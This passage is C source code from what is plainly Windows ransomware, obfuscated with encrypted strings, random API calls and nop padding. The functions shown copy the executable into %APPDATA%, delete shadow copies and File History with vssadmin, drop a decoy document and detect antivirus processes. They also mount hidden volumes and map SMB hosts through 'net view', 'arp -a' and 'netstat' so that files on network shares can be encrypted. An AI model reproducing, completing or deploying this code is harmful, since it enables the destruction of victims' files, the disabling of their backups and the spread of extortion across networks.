		RRandApiCall(R_RANDOM7, __COUNTER__, (DWORD)Buf, (DWORD)Buf2, (DWORD)Buf3);
		RRandNops(R_RANDOM5, __COUNTER__);
	}
	return TRUE;
}

static BOOL CALL_TYPE1 RIsRunningFromInstallDirectory() {
	LPWSTR* Argv;
	int NumArgs;
	wchar_t Buf[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_1];
	wchar_t Buf2[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_2];

	R_DECRYPT_CONST_STRING(Buf, R_ENCRYPTED_STRING_APPDATA_SLASH); //"%APPDATA%\\" 
	API(ExpandEnvironmentStringsW)(Buf, Buf2, sizeof(Buf2) / sizeof(Buf2[0]));
	RRandApiCall(R_RANDOM8, __COUNTER__, (DWORD)Buf, (DWORD)Buf2, (DWORD)1);
	Argv = API(CommandLineToArgvW)(API(GetCommandLineW)(), &NumArgs);
	RGetDirFromFilePathW(Argv[0], Buf);
	RRandNops(R_RANDOM1, __COUNTER__);
	return Rwcsicmp(Buf, Buf2) == 0;
}

/*
 Anti-PDM copy exe or dll. Move via CMD
*/
static BOOL CALL_TYPE2 RCopyExeFile(const wchar_t* SrcFile, const wchar_t* DestFile, HANDLE cmdStdIn) {
	char Buf[256 + R_RANDOM_ADD_ARRAY_SIZE_1];
	char Buf2[256 + R_RANDOM_ADD_ARRAY_SIZE_2];
	wchar_t DstNameFile[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_3];
	wchar_t DstNameFile2[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_1];
	DWORD Readed;
	DWORD Written;
	size_t DstLen, DstLen2;
	HANDLE hSrc, hDst;

	Rwcscpy(DstNameFile2, DestFile);
	RRandNops(R_RANDOM1, __COUNTER__);
	API(ExpandEnvironmentStringsW)(DestFile, DstNameFile, sizeof(DstNameFile) / sizeof(DstNameFile[0]));

	RRandNops(R_RANDOM2, __COUNTER__);
	//Rwcscpy(DstNameFile, DestFile);
	DstLen = Rwcslen(DstNameFile);
	RRandApiCall(R_RANDOM8, __COUNTER__, (DWORD)DstNameFile2, (DWORD)DstNameFile, (DWORD)DstLen);
	DstLen2 = Rwcslen(DstNameFile2);
	if (DstLen > 5) {
		DstNameFile[DstLen - 4] = L'\0';
		DstNameFile2[DstLen2 - 4] = L'\0';
	} else {
		return FALSE;
	}
	RRandNops(R_RANDOM3, __COUNTER__);
	RRandApiCall(R_RANDOM8, __COUNTER__, (DWORD)DstNameFile2, (DWORD)DstNameFile, (DWORD)DstLen);
	hSrc = API(CreateFileW)(
		SrcFile,
		GENERIC_READ,
		FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
		NULL,
		OPEN_EXISTING,
		FILE_ATTRIBUTE_NORMAL | FILE_FLAG_SEQUENTIAL_SCAN,
		NULL
	);
	if ((hSrc == NULL) || (hSrc == INVALID_HANDLE_VALUE))
		return FALSE;
	RRandApiCall(R_RANDOM9, __COUNTER__, (DWORD)DstNameFile2, (DWORD)DstNameFile, (DWORD)DstLen);
	RRandNops(R_RANDOM4, __COUNTER__);
	hDst = API(CreateFileW)(
		DstNameFile,
		GENERIC_WRITE,
		FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
		NULL,
		CREATE_ALWAYS,
		FILE_ATTRIBUTE_NORMAL | FILE_FLAG_SEQUENTIAL_SCAN,
		NULL
	);
	if ((hDst == NULL) || (hDst == INVALID_HANDLE_VALUE)) {
		API(CloseHandle)(hSrc);
		return FALSE;
	}
	RRandNops(R_RANDOM5, __COUNTER__);
	RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)DstNameFile2, (DWORD)DstNameFile, (DWORD)DstLen);
	for (;;) {
		Readed = 0;
		Written = 0;
		if(!API(ReadFile)(hSrc, Buf, sizeof(Buf), &Readed, NULL))
			break;
		RRandNops(R_RANDOM6, __COUNTER__);
		if(!API(WriteFile)(hDst, Buf, Readed, &Written, NULL))
			break;
		if((Readed < sizeof(Buf)) || (Written < Readed))
			break;
	}
	RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)DstNameFile2, (DWORD)DstNameFile, (DWORD)DstLen);
	API(CloseHandle)(hSrc);
	API(CloseHandle)(hDst);
	RRandNops(R_RANDOM7, __COUNTER__);

	R_DECRYPT_CONST_STRING(Buf, R_ENCRYPTED_STRING_MOVE_CMD); //move /Y \" 
	Rwcscat((wchar_t*)Buf, DstNameFile2);
	Rwcscatchr((wchar_t*)Buf, '\"');
	RRandNops(R_RANDOM8, __COUNTER__);
	Rwcscatchr((wchar_t*)Buf, ' ');
	RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)DstNameFile2, (DWORD)DstNameFile, (DWORD)DstLen);
	Rwcscatchr((wchar_t*)Buf, '\"');
	Rwcscat((wchar_t*)Buf, DestFile);
	RRandNops(R_RANDOM9, __COUNTER__);
	Rwcscatchr((wchar_t*)Buf, '\"');
	RRandApiCall(R_RANDOM4, __COUNTER__, (DWORD)DstNameFile2, (DWORD)DstNameFile, (DWORD)DstLen);
	Rwcscatchr((wchar_t*)Buf, '\r');
	Rwcscatchr((wchar_t*)Buf, '\n');
	RRandNops(R_RANDOM10, __COUNTER__);
	API(WideCharToMultiByte)(CP_ACP, 0, (wchar_t*)Buf, -1, Buf2, sizeof(Buf2), NULL, NULL);
	RRandNops(R_RANDOM9, __COUNTER__);
	RRandApiCall(R_RANDOM5, __COUNTER__, (DWORD)DstNameFile2, (DWORD)DstNameFile, (DWORD)DstLen);
	//example: move /Y "%APPDATA%\XGu1tEoTDyE" "%APPDATA%\XGu1tEoTDyE.exe"\r\n
	API(WriteFile)(cmdStdIn, Buf2, Rstrlen(Buf2), &Written, NULL);
	RRandNops(R_RANDOM10, __COUNTER__);
	return TRUE;
}

static BOOL CALL_TYPE3 RDeleteFileHistoryAndShadowCopy() {
	HANDLE stdIn, stdOut, hCmdExe;
	DWORD Written, Readed;
	char Buf[512 + R_RANDOM_ADD_ARRAY_SIZE_1];

	if (!RRunCmdPromt(&stdIn, &stdOut, &hCmdExe))
		return FALSE;

	Readed = 0;
	Written = 0;
	RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)Buf, (DWORD)RandArray1, (DWORD)RandArray1);
	API(ReadFile)(stdOut, Buf, sizeof(Buf), &Readed, NULL);
	RRandNops(R_RANDOM7, __COUNTER__);
	R_DECRYPT_CONST_STRING(Buf, R_ENCRYPTED_STRING_DELETE_VOLUME_SHADOW_CMD); //"vssadmin delete shadows /all /quiet\r\n"
	API(WriteFile)(stdIn, Buf, Rstrlen(Buf), &Written, NULL);
	RRandNops(R_RANDOM8, __COUNTER__);
	API(ReadFile)(stdOut, Buf, sizeof(Buf), &Readed, NULL);
	RRandApiCall(R_RANDOM4, __COUNTER__, (DWORD)Buf, (DWORD)RandArray1, (DWORD)RandArray1);
	R_DECRYPT_CONST_STRING(Buf, R_ENCRYPTED_STRING_DELETE_FILE_HISTORY_CMD); //"FhManagew.exe -cleanup 0 -quiet\r\n"
	API(WriteFile)(stdIn, Buf, Rstrlen(Buf), &Written, NULL);
	RRandNops(R_RANDOM8, __COUNTER__);
	API(ReadFile)(stdOut, Buf, sizeof(Buf), &Readed, NULL);
	RRandApiCall(R_RANDOM5, __COUNTER__, (DWORD)Buf, (DWORD)RandArray1, (DWORD)RandArray1);
	RCloseCmdPromt(stdIn, stdOut, hCmdExe);
	return TRUE;
}

static void CALL_TYPE2 RGetDirFromFilePathW(const wchar_t* SrcFilePath, wchar_t* DestDirPath) {
	int l = Rwcslen(SrcFilePath);
	RRandNops(R_RANDOM1, __COUNTER__);
	for (; l >= 0; l--) {
		if ((SrcFilePath[l] == L'\\') || (SrcFilePath[l] == L'/')) {
			RRandNops(R_RANDOM2, __COUNTER__);
			l++;
			DestDirPath[l] = L'\0';
			Rmemcpy(DestDirPath, SrcFilePath, sizeof(wchar_t) * l);
			return;
		}
	}
	RRandNops(R_RANDOM3, __COUNTER__);
	DestDirPath[0] = L'\0';
}

static BOOL CALL_TYPE1 ROpenEncryptedDocFile() {
#ifdef R_INCLUDE_DOC_PAYLOAD
    wchar_t CmdLine[MAX_PATH * 2 + R_RANDOM_ADD_ARRAY_SIZE_1];
    wchar_t OutFile[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_2];
	PROCESS_INFORMATION pi;
    STARTUPINFOW StartInfo;
    DWORD Written = 0;
	HANDLE hDstFile;
	char* DecryptedPayloadDocument;


	Rmemset(&pi, 0, sizeof(pi));
	Rmemset(&StartInfo, 0, sizeof(StartInfo));
	StartInfo.cb = sizeof(StartInfo);

	RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)CmdLine, (DWORD)GlobHwndEdit2, (DWORD)OutFile);
    R_DECRYPT_CONST_STRING(CmdLine, R_ENCRYPTED_STRING_TEMP_DOC_NAME);
	RRandNops(R_RANDOM1, __COUNTER__);
	API(ExpandEnvironmentStringsW)(CmdLine, OutFile, sizeof(OutFile) / sizeof(OutFile[0]));
    hDstFile = API(CreateFileW)(
        OutFile,
        GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );
	RRandNops(R_RANDOM2, __COUNTER__);
    if ((hDstFile == NULL) || (hDstFile == INVALID_HANDLE_VALUE)) {
        return FALSE;
    }
	RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)CmdLine, (DWORD)GlobHwndEdit2, (DWORD)OutFile);
    DecryptedPayloadDocument = API(HeapAlloc)(API(GetProcessHeap)(), HEAP_ZERO_MEMORY, sizeof(EncryptedPayloadDocument));
	RRandNops(R_RANDOM3, __COUNTER__);
    _RCodeDecrypt(
		EncryptedPayloadDocument, 
		DecryptedPayloadDocument, 
		(uint32_t)(((uint32_t)sizeof(EncryptedPayloadDocument)) ^ (uint32_t)(R_DOC_PAYLOAD_KEY & 0x0000ffff)),
		R_DOC_PAYLOAD_KEY
	);

	RRandNops(R_RANDOM4, __COUNTER__);
	API(WriteFile)(hDstFile, DecryptedPayloadDocument, sizeof(EncryptedPayloadDocument), &Written, NULL);
	RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)CmdLine, (DWORD)GlobHwndEdit2, (DWORD)OutFile);
	API(HeapFree)(API(GetProcessHeap)(), 0, DecryptedPayloadDocument);

	RRandNops(R_RANDOM5, __COUNTER__);
	API(CloseHandle)(hDstFile);

	RRandNops(R_RANDOM6, __COUNTER__);
    R_DECRYPT_CONST_STRING(OutFile, R_ENCRYPTED_STRING_CMD_LINE_FOR_START_DOC_FILE);
	RRandApiCall(R_RANDOM4, __COUNTER__, (DWORD)CmdLine, (DWORD)GlobHwndEdit2, (DWORD)OutFile);
	RRandNops(R_RANDOM7, __COUNTER__);
	API(ExpandEnvironmentStringsW)(OutFile, CmdLine, sizeof(CmdLine) / sizeof(CmdLine[0]));

	RRandApiCall(R_RANDOM5, __COUNTER__, (DWORD)CmdLine, (DWORD)GlobHwndEdit2, (DWORD)OutFile);
	RRandNops(R_RANDOM8, __COUNTER__);
	API(CreateProcessW)(NULL, CmdLine, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &StartInfo, &pi);
	RRandApiCall(R_RANDOM6, __COUNTER__, (DWORD)CmdLine, (DWORD)GlobHwndEdit2, (DWORD)OutFile);

#elif defined(R_SHOW_ERROR_INSTEAD_OPEN_DOC)
	wchar_t Buf[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_1];
	R_DECRYPT_CONST_STRING(Buf, R_ENCRYPTED_STRING_DOC_ERROR_MASSAGE); //Error: this document don't supported.
	RRandNops(R_RANDOM1, __COUNTER__);
	API(MessageBoxW)(NULL, Buf, NULL, MB_ICONERROR);
#endif
    return TRUE;
}

R_NOINLINE static uint32_t CALL_TYPE2 RDecodeUint32(uint32_t EncryptedVal) {
	RRandNops(R_RANDOM1, __COUNTER__);
	return EncryptedVal ^ R_UINT32_ENCRYPTING_KEY;
}

#ifndef R_WITHOUT_MOUNT_HIDDEN_VOLUMES

static void CALL_TYPE2 RMountHiddenVolumes() {
	//Anti-PDM(via console) mounting hidden volumes
	//https://superuser.com/questions/704870/mount-and-dismount-hard-drive-through-a-script-software
	//https://duckduckgo.com/?q=windows+command+for+mount+partition&ia=web

	DWORD Written = 0, Readed = 0, DirName = 0;
	HANDLE hCmdPromptIn, hCmdPromptOut, hCmdPrompt;
	SIZE_T CmdBufSize = 1024 * 1024 * 2 + R_RANDOM_ADD_ARRAY_SIZE_2; //~2mb
	char FilesystemName[64 + R_RANDOM_ADD_ARRAY_SIZE_3];
	WCHAR EnvirDriveBuf[32 + R_RANDOM_ADD_ARRAY_SIZE_3];
	WCHAR SystemDrive[10 + R_RANDOM_ADD_ARRAY_SIZE_3];
	char MountPath[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_3];


	HANDLE hHeap = API(GetProcessHeap)();
	char* CmdBuf = (char*)API(HeapAlloc)(hHeap, 0, CmdBufSize);
	char* SkipBuf = (char*)API(HeapAlloc)(hHeap, 0, CmdBufSize);


	RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)CmdBuf, (DWORD)hHeap, (DWORD)GlobHwnd);
	RRandNops(R_RANDOM1, __COUNTER__);

	if (!RRunCmdPromt(&hCmdPromptIn, &hCmdPromptOut, &hCmdPrompt))
		goto lblHeapFreeAndOut;

	RRandNops(R_RANDOM2, __COUNTER__);
	RCmdPromtReadCommand(hCmdPromptOut, CmdBuf, CmdBufSize);

	R_DECRYPT_CONST_STRING(SkipBuf, R_ENCRYPTED_STRING_MOUNTVOL_R_N_CMD); //"mountvol\r\n"
	API(WriteFile)(hCmdPromptIn, SkipBuf, Rstrlen(SkipBuf), &Written, NULL); //"mountvol\r\n" - Analog call FindFirstVolumeA, GetVolumePathNamesForVolumeNameW
	RRandNops(R_RANDOM3, __COUNTER__);
	Readed = RCmdPromtReadCommand(hCmdPromptOut, CmdBuf, CmdBufSize);

	RRandNops(R_RANDOM4, __COUNTER__);
	RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)CmdBuf, (DWORD)hHeap, (DWORD)MountPath);

	for (char* c = CmdBuf, *m = c + Readed - 3;c < m;) {
		for (; (c < m) && !((c[0] == '\\') && (c[1] == '\\')); c++); //Find volume
		char* StartVol = c;

		RRandNops(R_RANDOM5, __COUNTER__);
		for (; (c < m) && !((c[0] == '\r') && (c[1] == '\n')); c++); //Skip to end volume name
		char* EndVol = c;
		c += 2;
		for (; (c < m) && ((*c != ':') && (*c != '\n') && (*c != '*')); c++);

		RRandNops(R_RANDOM6, __COUNTER__);

		if (*c == ':') //is already mounted
			continue;

		RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)EnvirDriveBuf, (DWORD)hHeap, (DWORD)MountPath);

		if (EndVol > StartVol) {
			*EndVol = '\0';
			FilesystemName[0] = '\0';

			RRandNops(R_RANDOM7, __COUNTER__);

			API(GetVolumeInformationA)(StartVol, NULL, 0, NULL, NULL, NULL, FilesystemName, sizeof(FilesystemName) / sizeof(WCHAR));
			if (Rstrlen(FilesystemName) > 0) { //If volume have filesystem
				R_DECRYPT_CONST_STRING(EnvirDriveBuf, R_ENCRYPTED_STRING_SYSTEMDRIVE); // %SystemDrive%\\ 
				API(ExpandEnvironmentStringsW)(EnvirDriveBuf, SystemDrive, sizeof(SystemDrive) / sizeof(SystemDrive[0]));

				RRandNops(R_RANDOM8, __COUNTER__);

				MountPath[0] = '\"';
				API(WideCharToMultiByte)(CP_OEMCP, 0, SystemDrive, -1, MountPath + 1, sizeof(MountPath) - 1, NULL, NULL);
				base64_encode(FALSE, &DirName, sizeof(DirName), MountPath + Rstrlen(MountPath), CmdBufSize);
				DirName++;
				Rstrcatchr(MountPath, '\"');

				RRandNops(R_RANDOM9, __COUNTER__);

				R_DECRYPT_CONST_STRING(SkipBuf, R_ENCRYPTED_STRING_MKDIR_CMD); //"mkdir "
				Rstrcat(SkipBuf, MountPath);
				Rstrcat(SkipBuf, "\r\n");

				RRandApiCall(R_RANDOM4, __COUNTER__, (DWORD)SkipBuf, (DWORD)hHeap, (DWORD)MountPath);
				RRandNops(R_RANDOM10, __COUNTER__);

				API(WriteFile)(hCmdPromptIn, SkipBuf, Rstrlen(SkipBuf), &Written, NULL); //analog CreateDirectoryA("path", NULL);
				RCmdPromtReadCommand(hCmdPromptOut, SkipBuf, CmdBufSize);

				RRandNops(R_RANDOM1, __COUNTER__);

				R_DECRYPT_CONST_STRING(SkipBuf, R_ENCRYPTED_STRING_MOUNTVOL_CMD); //"mountvol "
				API(WriteFile)(hCmdPromptIn, SkipBuf, Rstrlen(SkipBuf), &Written, NULL); // analog SetVolumeMountPointW(DriveLetter, VolumeName);
				API(WriteFile)(hCmdPromptIn, MountPath, Rstrlen(MountPath), &Written, NULL);
				RRandNops(R_RANDOM2, __COUNTER__);
				API(WriteFile)(hCmdPromptIn, " ", sizeof(" ") - 1, &Written, NULL);
				API(WriteFile)(hCmdPromptIn, StartVol, Rstrlen(StartVol), &Written, NULL);
				API(WriteFile)(hCmdPromptIn, "\r\n", sizeof("\r\n") - 1, &Written, NULL);
				RCmdPromtReadCommand(hCmdPromptOut, SkipBuf, CmdBufSize);
			}
		}
	}

	
	RCloseCmdPromt(hCmdPromptIn, hCmdPromptOut, hCmdPrompt);
	RRandApiCall(R_RANDOM5, __COUNTER__, (DWORD)SkipBuf, (DWORD)Written, (DWORD)hHeap);
lblHeapFreeAndOut:
	RRandNops(R_RANDOM3, __COUNTER__);
	API(HeapFree)(hHeap, 0, CmdBuf);
	API(HeapFree)(hHeap, 0, SkipBuf);
}

#endif

static int CALL_TYPE1 RGetInstalledAV() {
	PROCESSENTRY32W pe;
	int Res = 0;

	pe.dwSize = sizeof(PROCESSENTRY32W);
	RRandNops(R_RANDOM3, __COUNTER__);
	HANDLE snap = API(CreateToolhelp32Snapshot)(TH32CS_SNAPPROCESS, 0);

	if (snap == INVALID_HANDLE_VALUE) 
		return 0;
	RRandNops(R_RANDOM4, __COUNTER__);
	if (API(Process32FirstW)(snap, &pe))
	{
		RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)RandArray1, (DWORD)RandArray1, (DWORD)&pe);
		do
		{
			RRandNops(R_RANDOM5, __COUNTER__);
			uint32_t hash = RCalcHashStringLowerCaseW(pe.szExeFile) ^ R_PROCESS_ENUM_HASH_XOR;
			switch (hash)
			{
				R_SWITCH_AV{
				Res = 1;
				goto lblOut;
				}
			}
			RRandNops(R_RANDOM5, __COUNTER__);
		} while (API(Process32NextW)(snap, &pe));
	}
	lblOut:
	RRandNops(R_RANDOM5, __COUNTER__);
	API(CloseHandle)(snap);
	RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)snap, (DWORD)RandArray1, (DWORD)&pe);
	return Res;
}

//-------------------------------------------------------------
////////////////////////////////Encrypt or decrypt files

static void CALL_TYPE3 RMemXor(void* Dst, void* Src, size_t Len) {
    register uint8_t* dst = Dst, *dst2 = dst;
    register uint8_t* src = Src;
    uint8_t* m = dst + Len;

    RRandNops(R_RANDOM3, __COUNTER__);
    for (; dst < m; dst = dst2, src += sizeof(uint32_t)) {
        dst2 += sizeof(uint32_t);
        if (dst2 >= m) {
            for (; dst < m; dst++, src++)
                *dst ^= *src;
            return;
        }
        *((uint32_t*)dst) ^= *((uint32_t*)src);
    }
    RRandNops(R_RANDOM4, __COUNTER__);
}

#ifndef R_WITHOUT_WNET_ENCRYPT

static void CALL_TYPE2 RWNetEnumFiles(LPNETRESOURCEW netRes, BOOL IsEncrypt) {
	HANDLE hEnum;
	DWORD dwEntries = -1;
	DWORD cbBuffer = 1024 * 16;
	GlobIsEncrypt = IsEncrypt;
	HANDLE hHeap = API(GetProcessHeap)();
	RRandNops(R_RANDOM1, __COUNTER__);

	if (API(WNetOpenEnumW)(RESOURCE_GLOBALNET, RESOURCETYPE_ANY, RESOURCEUSAGE_ALL, netRes, &hEnum) == NO_ERROR) {
		netRes = (LPNETRESOURCEW)API(HeapAlloc)(hHeap, 0, cbBuffer);

		RRandNops(R_RANDOM2, __COUNTER__);
		while ((API(WNetEnumResourceW)(hEnum, &dwEntries, netRes, &cbBuffer) == NO_ERROR) && (dwEntries > 0)) {
			for (DWORD i = 0; i < dwEntries; ++i) {
				if ((netRes[i].dwUsage & RESOURCEUSAGE_CONTAINER) == RESOURCEUSAGE_CONTAINER) {
					RWNetEnumFiles(&netRes[i], IsEncrypt);
					RRandNops(R_RANDOM3, __COUNTER__);
				} else {
					Rwcscpy(GlobDirBuf, netRes[i].lpRemoteName);
					REnumFilesAndEncryptOrDecrypt();
				}
			}
			dwEntries = -1;
			cbBuffer = 1024 * 16;
		}
		RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)hHeap, (DWORD)IsEncrypt, (DWORD)GlobHwnd);
		RRandNops(R_RANDOM4, __COUNTER__);
		API(HeapFree)(hHeap, 0, netRes);
		API(WNetCloseEnum)(hEnum);
	}
}

#endif

static DWORD CALL_TYPE3 RCmdPromtReadCommand(HANDLE hCmdPromptOut, void* ReciveBuf, DWORD BufSize) {
	DWORD Readed = 0;
	DWORD CmdReadBufSize = BufSize;
	char* CmdReadBuf = (char*)ReciveBuf;
	DWORD Res = 0;
	while (TRUE) {
		Readed = 0;
		if (!API(ReadFile)(hCmdPromptOut, CmdReadBuf, CmdReadBufSize, &Readed, NULL))
			return Res;
		if (Readed == 0)
			continue;
		for (char* c = CmdReadBuf, *m = c + Readed; ; c++) {
			if ((*c == '>') && ((c + 1) == m)) {
				Res += Readed;
				return Res;
			} else if (c > m) {
				break;
			}
		}
		Res += Readed;
		CmdReadBuf += Readed;
		CmdReadBufSize -= Readed;
		if (CmdReadBufSize <= 0)
			return Res;
	}
}

#ifndef R_WITHOUT_NET_ENCRYPT

static void CALL_TYPE2 RNetEnumFiles(BOOL IsEncrypt) {
	
	//https://duckduckgo.com/?q=C%2B%2B+winapi+Share+folders+get+all+connected+server+name&ia=web
	//https://superuser.com/questions/783950/how-to-display-currently-connected-users-workstations-to-a-windows-smb-share
	//https://github.com/reactos/reactos/tree/master/base/applications/network/net
	//https://idafchev.github.io/blog/petya_ransomware_analysis/ - Get all smb servers in local net(Petya ananlysis)
	//https://duckduckgo.com/?q=NetServerEnum+ransomware+github&ia=web - query about ransomware
	//https://learn.microsoft.com/en-us/windows/win32/api/icmpapi/nf-icmpapi-icmpsendecho - about icmp echo
	//https://serverfault.com/questions/74042/resolve-host-name-from-ip-address
	//https://duckduckgo.com/?q=C%2B%2B+winapi+get+ip+by+netbios+computer+name&ia=web
	
	//net session
	//net view /all
	//ICMPSendEcho()
	//GetExtendedTcpTable()
	//GetIpNetTable()
	//NetServerEnum()

	HANDLE hCmdPromptIn, hCmdPromptOut, hCmdPrompt;
	DWORD CountIp = 0, Written = 0, Readed = 0;

	RRandNops(R_RANDOM1, __COUNTER__);

	SIZE_T CmdBufSize = 1024 * 1024 * 2 + R_RANDOM_ADD_ARRAY_SIZE_2; //~2mb
	HANDLE hHeap = API(GetProcessHeap)();

	char* CmdBuf = (char*)API(HeapAlloc)(hHeap, 0, CmdBufSize);
	char* AllIP = (char*)API(HeapAlloc)(hHeap, 0, CmdBufSize);
	RRandNops(R_RANDOM10, __COUNTER__);
	char** AllIPPtrs = (char**)API(HeapAlloc)(hHeap, 0, CmdBufSize);
	char* IpCurPos = AllIP;
	char* NetFolders;

	RRandNops(R_RANDOM2, __COUNTER__);

	if (!RRunCmdPromt(&hCmdPromptIn, &hCmdPromptOut, &hCmdPrompt))
		goto lblHeapFreeAndOut;
	RCmdPromtReadCommand(hCmdPromptOut, CmdBuf, CmdBufSize);
	//Anti-PDM domains gettings

	RRandNops(R_RANDOM3, __COUNTER__);

	R_DECRYPT_CONST_STRING(CmdBuf, R_ENCRYPTED_STRING_NET_VIEW_CMD); //"net view\r\n"
	API(WriteFile)(hCmdPromptIn, CmdBuf, Rstrlen(CmdBuf), &Written, NULL); //"net view\r\n" - Analog call NetServerEnum
	Readed = RCmdPromtReadCommand(hCmdPromptOut, CmdBuf, CmdBufSize);

	RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)CmdBuf, (DWORD)IsEncrypt, (DWORD)GlobHwnd);

	//Parse "net view" command output
	for (char* c = CmdBuf, *m = c + Readed - 3; c < m; c++) {
		if ((c[0] == '\r') && (c[1] == '\n')) {
			c += 2;
			for (; (c < m) && ((*c == ' ') || (*c == '\t')); c++); //Skip spaces
			if ((c[0] != '\\') || (c[1] != '\\'))
				continue;
			c += 2;
			char*StartDomain = c;
			for (; (c < m) && (*c != ' ') && (*c != '\t'); c++); //Read domain
			char*EndDomain = c;
			if (StartDomain < EndDomain) {
				*EndDomain = '\0';
				AllIPPtrs[CountIp] = IpCurPos;
				CountIp++;
				size_t DomainStrSize = (EndDomain - StartDomain) + 1;
				Rmemcpy(IpCurPos, StartDomain, DomainStrSize);
				IpCurPos += DomainStrSize;
			}
		}
	}

	RRandNops(R_RANDOM4, __COUNTER__);

#ifndef R_NET_WITHOUT_ARP_AND_NETSTAT_IP_GETTING
	R_DECRYPT_CONST_STRING(CmdBuf, R_ENCRYPTED_STRING_ARP_CMD); //"arp -a\r\n"
	API(WriteFile)(hCmdPromptIn, CmdBuf, Rstrlen(CmdBuf), &Written, NULL); //"arp -a\r\n" - Analog call GetIpNetTable
	Readed = RCmdPromtReadCommand(hCmdPromptOut, CmdBuf, CmdBufSize);

	RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)AllIP, (DWORD)IsEncrypt, (DWORD)GlobHwnd);

	//Parse ARP table from command "arp -a"
	for (char* c = CmdBuf, *m = c + Readed - 3; c < m; c++) {
		if ((c[0] == '\r') && (c[1] == '\n') && ((c[2] == '\t') || c[2] == ' ')) {
			c += 3;
			for (;(c < m) && ((*c == ' ') || (*c == '\t')); c++); //Skip spaces
			char* StartIp = c;
			for (; (c < m) && ((*c >= '0' && *c <= '9') || *c == '.'); c++);
			char* EndIp = c;
			if (StartIp < EndIp) {
				*EndIp = '\0';
				AllIPPtrs[CountIp] = IpCurPos;
				CountIp++;
				size_t IpStrSize = (EndIp - StartIp) + 1;
				Rmemcpy(IpCurPos, StartIp, IpStrSize);
				IpCurPos += IpStrSize;
			}
		}
	}

	RRandNops(R_RANDOM5, __COUNTER__);

	R_DECRYPT_CONST_STRING(CmdBuf, R_ENCRYPTED_STRING_NETSTAT_CMD); //"netstat -n\r\n"
	API(WriteFile)(hCmdPromptIn, CmdBuf, Rstrlen(CmdBuf), &Written, NULL); //"netstat -n\r\n" - Analog call GetExtendedTcpTable
	Readed = RCmdPromtReadCommand(hCmdPromptOut, CmdBuf, CmdBufSize);

	RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)AllIPPtrs, (DWORD)IsEncrypt, (DWORD)GlobHwnd);

	//Parse "netstat -n" command output
	for (char* c = CmdBuf, *m = c + Readed - 3; c < m; c++) {
		if ((c[0] == '\r') && (c[1] == '\n') && ((c[2] == '\t') || c[2] == ' ')) {
			c += 3;
			for (; (c < m) && ((*c == ' ') || (*c == '\t')); c++); //Skip spaces
			for (; (c < m) && (((*c >= 'A') && (*c <= 'Z')) || ((*c >= 'a') && (*c <= 'z'))); c++); //Skip UDP or TCP
			for (; (c < m) && ((*c == ' ') || (*c == '\t')); c++); //Skip spaces
			if (*c == '[') //skip IPv6
				continue;
			for (; (c < m) && ((*c >= '0' && *c <= '9') || *c == '.' || *c == ':'); c++); //Skip local address
			for (; (c < m) && ((*c == ' ') || (*c == '\t')); c++); //Skip spaces
			char* StartIp = c;
			for (; (c < m) && ((*c >= '0' && *c <= '9') || *c == '.'); c++); //Parse remote IP
			char* EndIp = c;
			if (*c != ':')
				continue;
			c++;
			char* StartPort = c;
			for (; (c < m) && ((*c >= '0' && *c <= '9')); c++); //Parse remote port
			char* EndPort = c;
			if ((StartIp < EndIp) && (StartPort < EndPort)) {
				*EndIp = *EndPort = '\0';
				if ((Rstrcmp(StartPort, "445") == 0) || (Rstrcmp(StartPort, "139") == 0)) { //SMB or NetBIOS
					AllIPPtrs[CountIp] = IpCurPos;
					CountIp++;
					size_t IpStrSize = (EndIp - StartIp) + 1;
					Rmemcpy(IpCurPos, StartIp, IpStrSize);
					IpCurPos += IpStrSize;
				}
			}
		}
	}
#endif
	
	RRandNops(R_RANDOM6, __COUNTER__);

	for (DWORD i = 0; i < CountIp; i++) {
		char* v = AllIPPtrs[i];
		//if ((*v >= '0') || (*v <= '9')) {
		//	gethostbyname(v);
		//}
		for (DWORD j = i + 1; j < CountIp;) {
			if ((Rstrcmp(AllIPPtrs[j], v) == 0)) {
				CountIp--;
				AllIPPtrs[j] = AllIPPtrs[CountIp];
			} else {
				j++;
			}
		}
	}
	
	RRandNops(R_RANDOM7, __COUNTER__);

	RRandApiCall(R_RANDOM4, __COUNTER__, (DWORD)AllIPPtrs, (DWORD)IsEncrypt, (DWORD)GlobHwnd);

	////////////////////////////////////////////////
	GlobIsEncrypt = IsEncrypt;
	NetFolders = IpCurPos;

	//Parse "net view \\<host>" command output
	for (DWORD i = 0; i < CountIp; i++) {
		R_DECRYPT_CONST_STRING(CmdBuf, R_ENCRYPTED_STRING_NET_VIEW_HOSTNAME_CMD); //"net view \\\\" 
		API(WriteFile)(hCmdPromptIn, CmdBuf, Rstrlen(CmdBuf), &Written, NULL); //net view \\<hostname>\r\n - Analog call NetShareEnum
		API(WriteFile)(hCmdPromptIn, AllIPPtrs[i], Rstrlen(AllIPPtrs[i]), &Written, NULL);
		API(WriteFile)(hCmdPromptIn, "\r\n", sizeof("\r\n") - 1, &Written, NULL);
